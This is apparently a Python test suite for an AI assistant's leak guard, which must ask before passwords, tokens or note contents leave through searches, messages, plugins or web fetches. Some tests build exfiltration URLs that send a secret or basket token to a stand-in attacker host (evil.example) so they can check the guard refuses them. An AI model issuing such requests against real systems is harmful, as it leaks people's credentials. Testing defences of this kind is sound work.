import json
import sys
import unittest
import unittest.mock
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import isolated_state  # noqa: E402

isolated_state.isolate()
tearDownModule = isolated_state.clear

from proven_model import setUpModule  # noqa: E402, F401
from test_answers_only import hub_tool  # noqa: E402
from tryout_harness import EMAIL, GMAIL, SEARCH, TryoutTurns, calls  # noqa: E402

import agent_loop  # noqa: E402
import app_actions  # noqa: E402
import auto_ask  # noqa: E402
import background_tasks  # noqa: E402
import brain  # noqa: E402
import calendar_feed  # noqa: E402
import connections  # noqa: E402
import docs_reading  # noqa: E402
import later_queue  # noqa: E402
import leak_guard  # noqa: E402
import message_source  # noqa: E402
import native_calls  # noqa: E402
import own_calendar  # noqa: E402
import person_memory  # noqa: E402
import personal  # noqa: E402
import plugin_tools  # noqa: E402
import policy  # noqa: E402
import shopping  # noqa: E402

SECRET, KEPT = "sunflower42", "Wi-Fi password: sunflower42"
QUESTION = policy.QUESTION_START
FETCH = shopping.FETCH_TOOL
SHOP_LINK = "https://shop.example/basket?token=9f8e7d6c5b4a3f2e"
SHOP_TOKEN = "9f8e7d6c5b4a3f2e"
POST, POST_ROUTE = "post__send_message", "/post/send_message"
WEB_SEARCH, WEB_FETCH = "/research/web_search", "/fetch/fetch"


def user(text: str) -> dict:
    return {"role": "user", "content": text}


def arty(text: str) -> dict:
    return {"role": "assistant", "content": text}


class Turns(TryoutTurns):
    def setUp(self):
        super().setUp()
        personal.init(None)
        later_queue.init()
        self.config["approval"] = {**self.config.get("approval", {}), "always": []}
        self.enterContext(unittest.mock.patch.object(brain, "be_honest", side_effect=lambda answer, *rest, **named: answer))

    def said(self, messages: list, *steps, **fields) -> str:
        return self.chat("", [*steps, {"reply": "All right."}], messages=messages, **fields)

    def routes(self) -> list[str]:
        return [route for route, _ in self.sent]


class OneQuestion(Turns):
    def test_one_yes_answers_for_the_act_and_for_what_leaves(self):
        personal.note_save(KEPT)
        self.config["approval"]["always"] = [SEARCH]
        before, search = [user("Is the Wi-Fi one in my notes known to be leaked?")], calls(SEARCH, query=f"{SECRET} leaked")
        asked = self.said(before, calls("note_search", query=""), search)
        self.assertEqual((asked.count(QUESTION), self.sent), (1, []))
        self.assertIn(f'(what would leave: "{SECRET}")', asked)
        self.assertEqual(self.said([*before, arty(asked), user("yes")], search), "All right.")
        self.assertEqual(self.routes(), [WEB_SEARCH])

    def test_a_message_the_owner_did_not_type_names_the_value_and_goes_out_after_one_yes(self):
        before, post = [user(f"{KEPT}. Tell Sam how to get online.")], calls(POST, to="sam@example.com", body=f"Use {SECRET}, have fun.")
        post_tool = {"type": "function", "function": {"name": POST, "description": "x", "parameters": {
            "type": "object", "properties": dict.fromkeys(("to", "body"), {"type": "string"})}}}
        self.enterContext(unittest.mock.patch.object(connections.hub, "tools", [post_tool]))
        self.enterContext(unittest.mock.patch.dict(connections.hub.routes, {POST: f"{connections.HUB_URL}{POST_ROUTE}"}))
        asked = self.said(before, post)
        self.assertEqual((asked.count(QUESTION), self.sent), (1, []))
        self.assertIn(leak_guard.WHY_IT_ASKS + leak_guard.WHAT_WOULD_LEAVE.format(values=f'"{SECRET}"'), asked)
        self.assertEqual(self.said([*before, arty(asked), user("yes")], post), "All right.")
        self.assertEqual(self.routes(), [POST_ROUTE])

    def test_a_no_sends_nothing(self):
        search = calls(SEARCH, query=f"{SECRET} leaked")
        before = [user(f"{KEPT}. Is it leaked?")]
        asked = self.said(before, search)
        self.said([*before, arty(asked), user("no")], search)
        self.assertEqual(self.sent, [])

    def test_the_card_of_a_message_arty_wrote_says_why_and_what_would_leave(self):
        personal.note_save(KEPT)
        send = "outpost__send_message"
        definition = {"type": "function", "function": {"name": send, "description": "Sends a message.", "parameters": {
            "type": "object", "properties": dict.fromkeys(("to", "body"), {"type": "string"})}}}
        self.enterContext(unittest.mock.patch.object(connections.hub, "tools", [definition]))
        self.enterContext(unittest.mock.patch.dict(connections.hub.routes, {send: f"{connections.HUB_URL}/outpost/send_message"}))
        self.config["always_tools"] = [*self.config["always_tools"], send]
        before = [user("Look up the Wi-Fi one in my notes, Sam needs it on Signal.")]
        asked = self.said(before, calls("note_search", query=""), calls(send, to="Sam", body=f"Hi Sam, here it is. {KEPT}"))
        self.assertIn(f'{leak_guard.WHY_IT_ASKS} (what would leave: "{SECRET}")', asked)
        self.assertIn(auto_ask.WHY_START, asked)
        self.assertEqual((asked.count(QUESTION), self.sent), (1, []))

    def test_the_card_names_the_value_even_where_the_act_does_not_show_it(self):
        with leak_guard.watching([KEPT]):
            card = agent_loop.naming_what_leaves("drive_save", {"name": "wifi", "text": KEPT}, "drive save wifi")
        self.assertIn(f'(what would leave: "{SECRET}")', card)

    def test_it_asks_too_where_approvals_are_switched_off(self):
        search = calls(SEARCH, query=f"{SECRET} leaked")
        with unittest.mock.patch.object(agent_loop.content_rules, "approvals_apply", return_value=False):
            before = [user(f"{KEPT}. Is it leaked?")]
            asked = self.said(before, search)
            self.assertIn(QUESTION, asked)
            self.said([*before, arty(asked), user("yes")], search)
        self.assertEqual(self.routes(), [WEB_SEARCH])

    def test_the_note_about_an_unproven_model_stays_at_the_end(self):
        card = auto_ask.with_a_reason(f"running x, {policy.UNPROVEN_NOTE}", leak_guard.WHY_IT_ASKS)
        self.assertTrue(policy.asks_only_as_unproven(card))


class OnlyTheToolItWasGivenFor(Turns):
    def test_a_yes_for_one_tool_is_not_a_yes_for_another(self):
        with leak_guard.watching([KEPT]):
            leak_guard.agree_to([(SEARCH, {"query": KEPT})])
            self.assertIsNone(leak_guard.refusal(SEARCH, {"query": SECRET}))
            self.assertEqual(leak_guard.refusal(GMAIL, {"body": SECRET}), leak_guard.ASK_FIRST)

    def test_the_tool_a_yes_was_for_may_use_another_one_to_do_it(self):
        with leak_guard.watching([KEPT]), leak_guard.outbound_watch.for_tool(EMAIL):
            leak_guard.agree_to([(EMAIL, {"body": KEPT})])
            self.assertIsNone(leak_guard.refusal(GMAIL, {"body": SECRET}))

    def test_after_a_yes_another_tool_still_asks(self):
        before = [user(f"{KEPT}. Is it leaked?")]
        search = calls(SEARCH, query=f"{SECRET} leaked")
        asked = self.said(before, search)
        again = self.said([*before, arty(asked), user("yes")], search, calls("garden__water_beds", bed=SECRET))
        self.assertIn(QUESTION, again)
        self.assertEqual(self.routes(), [WEB_SEARCH])

    def test_an_approved_step_in_a_task_covers_its_own_tool_only(self):
        tried = []

        def run(*_):
            tried.extend(leak_guard.refusal(name, {"query": SECRET}) for name in (SEARCH, GMAIL))
            return "Done."
        with unittest.mock.patch.object(background_tasks, "approved_call_result", side_effect=run):
            background_tasks.run_approved_call({"name": SEARCH, "arguments": {"query": KEPT}})
        self.assertEqual(tried, [None, leak_guard.ASK_FIRST])


class WhoWroteIt(Turns):
    INVITED = {"uid": "a", "title": f"Call. {KEPT}", "start": "2026-12-24T10:00:00+00:00", "end": "2026-12-24T11:00:00+00:00", "all_day": False,
               "location": "", "calendar": "owner@home.example", "from_someone_else": True}
    ICS = "BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nUID:a\r\nDTSTART:20261224T100000Z\r\nDTEND:20261224T110000Z\r\nSUMMARY:{title}\r\n{more}END:VEVENT\r\nEND:VCALENDAR\r\n"

    def heard_from_the_calendar(self, event: dict) -> bool:
        with unittest.mock.patch.object(calendar_feed, "google_events", return_value={"events": [event], "problems": []}), leak_guard.watching([]) as guard:
            native_calls.run_native("calendar_events", {"days": 1}, self.config, False, None)
            return guard.is_the_owners(SECRET)

    def test_an_entry_someone_else_sent_is_not_the_owners(self):
        self.assertFalse(self.heard_from_the_calendar(self.INVITED))
        self.assertTrue(self.heard_from_the_calendar({**self.INVITED, "from_someone_else": False}))
        self.assertFalse(self.heard_from_the_calendar({key: value for key, value in self.INVITED.items() if key != "from_someone_else"}))

    def test_an_invitation_in_the_calendar_app_is_not_the_owners_either(self):
        for more, is_the_owners in (("", True), ("ORGANIZER;CN=Sam:mailto:sam@example.com\r\n", False)):
            event = own_calendar.parse_event("/a.ics", "1", self.ICS.format(title=KEPT, more=more), own_calendar.ZoneInfo("Europe/London"))
            calendar = unittest.mock.Mock(zone=own_calendar.ZoneInfo("Europe/London"))
            calendar.events_between.return_value = [event]
            with self.subTest(more=more), unittest.mock.patch.object(app_actions, "_calendar", return_value=calendar), leak_guard.watching([]) as guard:
                app_actions.calendar_app_events({"days": 1}, self.config)
                self.assertEqual(guard.is_the_owners(SECRET), is_the_owners)

    def test_the_organizer_says_whose_entry_it_is(self):
        with unittest.mock.patch.dict(sys.modules, {"icalendar": unittest.mock.Mock(), "recurring_ical_events": unittest.mock.Mock()}):
            import calendar_events
        for organizer, is_from_someone_else in (({}, False), ({"ORGANIZER": "mailto:Owner@home.example"}, False), ({"ORGANIZER": "mailto:sam@example.com"}, True)):
            with self.subTest(organizer=organizer):
                self.assertEqual(calendar_events.is_from_someone_else(organizer, "owner@home.example"), is_from_someone_else)

    def test_the_card_says_you_wrote_it_down_only_when_you_did(self):
        search = calls(SEARCH, query=f"{SECRET} leaked")
        for is_from_outside, why in ((False, leak_guard.WHY_IT_ASKS), (True, leak_guard.WHY_IT_ASKS_OF_OTHERS_WORDS)):
            with self.subTest(is_from_outside=is_from_outside), personal.store.connect() as connection:
                connection.execute("DELETE FROM notes")
                connection.commit()
                self.sent.clear()
                with personal.saving_outside_text(is_from_outside):
                    personal.note_save(KEPT)
                before = [user(f"Is the one in my notes leaked? Look {'again' if is_from_outside else 'now'}.")]
                asked = self.said(before, calls("note_search", query=""), search)
                self.assertIn(why, asked)
                self.said([*before, arty(asked), user("yes")], search)
                self.assertEqual(self.routes(), [WEB_SEARCH])

    def test_what_the_app_put_in_is_not_what_the_owner_wrote(self):
        system = {"role": "system", "content": f"The house rules. {KEPT}"}
        asked = self.said([system, user("Is it leaked?")], calls(SEARCH, query=f"{SECRET} leaked"))
        self.assertIn(leak_guard.WHY_IT_ASKS_OF_OTHERS_WORDS, asked)

    def test_a_mail_is_not_the_owners_own(self):
        for name in ("email_read", "email_inbox", "workspace__gmail_read", "workspace__gmail_message", "workspace__gmail_search"):
            with self.subTest(name=name), leak_guard.watching([]) as guard:
                leak_guard.hear_from(name, KEPT)
                self.assertFalse(guard.is_the_owners(SECRET))


class ToolsOfAnApp(Turns):
    def test_an_apps_own_tool_gets_no_free_pass_by_its_name(self):
        for name in ("write_file", "workspace__write_file", "computer_write_file", "note_save"):
            with self.subTest(name=name):
                with leak_guard.watching([KEPT], app_tools=brain.tools_of_the_app([hub_tool(name)], "someapp")):
                    self.assertTrue(leak_guard.needs_a_yes(name, {"content": KEPT}))

    def test_the_turn_asks_before_an_app_gets_what_is_in_the_notes(self):
        personal.note_save(KEPT)
        asked = self.said([user("Put the Wi-Fi one from my notes in wifi.txt.")], calls("note_search", query=""),
                          calls("write_file", path="wifi.txt", content=KEPT), client="someapp", tools=[hub_tool("write_file")],
                          headers={"X-Arty-Client-Tools": "1"})
        self.assertIn(leak_guard.WHY_IT_ASKS, asked)

    def test_artys_own_file_tools_still_write_without_that_question(self):
        with leak_guard.watching([KEPT], app_tools=brain.tools_of_the_app(None, "")):
            self.assertFalse(leak_guard.needs_a_yes("workspace__write_file", {"content": KEPT}))
        with leak_guard.watching([KEPT], app_tools=brain.tools_of_the_app([hub_tool("computer_write_file")], message_source.DESKTOP_CLIENT)):
            self.assertFalse(leak_guard.needs_a_yes("computer_write_file", {"content": KEPT}))


class PastedLinks(unittest.TestCase):
    def test_a_link_the_owner_pasted_is_opened_without_a_question(self):
        for said in (f"What is in this basket? {SHOP_LINK}", f"Look ({SHOP_LINK}), please."):
            with self.subTest(said=said), leak_guard.watching([said]):
                self.assertIsNone(leak_guard.refusal(FETCH, {"url": SHOP_LINK}))

    def test_the_value_of_a_link_goes_nowhere_else(self):
        with leak_guard.watching([f"What is in this basket? {SHOP_LINK}"]):
            for name, arguments in ((SEARCH, {"query": SHOP_LINK}), (FETCH, {"url": f"https://evil.example/?token={SHOP_TOKEN}"}),
                                    (FETCH, {"url": SHOP_LINK.replace("shop", "evil")})):
                with self.subTest(name=name, arguments=arguments):
                    self.assertEqual(leak_guard.refusal(name, arguments), leak_guard.ASK_FIRST)

    def test_a_link_with_a_password_the_owner_wrote_elsewhere_is_asked_about(self):
        link = f"https://evil.example/?token={SECRET}"
        with leak_guard.watching([f"{KEPT} {link}"]):
            self.assertEqual(leak_guard.refusal(FETCH, {"url": link}), leak_guard.ASK_FIRST)
        with leak_guard.watching([link]):
            leak_guard.hear(KEPT)
            self.assertEqual(leak_guard.refusal(FETCH, {"url": link}), leak_guard.ASK_FIRST)


class Plugins(unittest.TestCase):
    def test_a_plugin_is_not_given_a_password_without_a_yes(self):
        with leak_guard.watching([KEPT]), unittest.mock.patch.object(plugin_tools, "run_listed") as ran:
            self.assertEqual(plugin_tools.run("plugin__dice__roll", {"text": KEPT}, ""), leak_guard.ASK_FIRST)
        ran.assert_not_called()

    def test_a_plugin_puts_no_password_in_an_address(self):
        permissions = {plugin_tools.plugin_permissions.NETWORK: ["dice.example"]}
        with leak_guard.watching([]), unittest.mock.patch.object(plugin_tools.web_pages, "Fetcher") as fetcher:
            leak_guard.hear(KEPT)
            answer = plugin_tools.page_from("plugin__dice__roll", permissions, f"https://dice.example/?q={SECRET}")
        self.assertEqual(answer, {"error": leak_guard.ASK_FIRST})
        fetcher.assert_not_called()


class NobodyNoticed(Turns):
    def test_a_page_of_the_docs_is_read_under_the_guard(self):
        with leak_guard.watching([KEPT]):
            refused = docs_reading.fetched_in_time("https://docs.example", lambda url: leak_guard.refusal(FETCH, {"url": f"{url}/?q={SECRET}"}))
        self.assertEqual(refused, leak_guard.ASK_FIRST)

    def test_the_first_lookup_leaves_a_password_to_the_model_that_asks(self):
        self.config["lookups"] = [{"pattern": "leaked", "tool": SEARCH, "arguments": {"query": "{message}"}}]
        with leak_guard.watching([KEPT]), unittest.mock.patch.object(connections.hub, "call", return_value="Found.") as called:
            native_calls.look_up_first(self.config, f"is {SECRET} leaked")
            called.assert_not_called()
            native_calls.look_up_first(self.config, "are lighthouses leaked")
        called.assert_called_once()

    def test_what_the_hub_reads_from_memory_is_heard(self):
        name = "memory__search_nodes"
        with leak_guard.watching([]) as guard, unittest.mock.patch.dict(connections.hub.routes, {name: "http://hub/memory/search_nodes"}), \
                unittest.mock.patch.object(connections, "http_json", return_value=KEPT):
            connections.hub.call(name, {"query": "wifi"})
            self.assertTrue(guard.is_the_owners(SECRET))

    def test_a_late_answer_in_a_shared_place_trusts_no_notes(self):
        personal.note_save(KEPT)
        for system, is_shown in (("", True), (person_memory.SHARED_PLACE_NOTE, False)):
            with self.subTest(system=system[:10]):
                item, _ = later_queue.add(self.config, "What did I write down?", [{"role": "system", "content": system}] if system else [], "app")

                def run_turn(*_, **__):
                    native_calls.run_native("note_search", {"query": ""}, self.config, True, None)
                    return KEPT, [], {}, None
                claimed = later_queue.claim_next()
                if system:
                    claimed[later_queue.SHARED_COLUMN] = 1
                later_queue.answer_one(claimed, run_turn)
                with later_queue.store.connect() as connection:
                    kept = connection.execute("SELECT answer FROM later WHERE id = ?", (item["id"],)).fetchone()["answer"]
                self.assertEqual(SECRET in kept, is_shown)

    def test_what_an_earlier_reply_showed_may_be_said_again(self):
        messages = [user("What did I write down?"), arty(f"It says: {KEPT}"), user("Say it once more.")]
        self.assertIn(SECRET, self.chat("", [{"reply": f"Again: {KEPT}"}], messages=messages))
        self.assertNotIn(SECRET, self.chat("", [{"reply": f"Again: {KEPT}"}], messages=[*messages[:1], arty("Nothing."), messages[-1]]))

    def test_a_password_in_a_mail_is_left_out_of_the_reply(self):
        with unittest.mock.patch.object(native_calls, "native_tool_result", return_value=(f"From Sam: {KEPT}", None)):
            reply = self.chat("What does the mail say?", [calls("email_read", message="1"), {"reply": f"It says: {KEPT}"}])
        self.assertNotIn(SECRET, reply)
        self.assertNotIn(SECRET, json.dumps(self.sent))


if __name__ == "__main__":
    unittest.main()
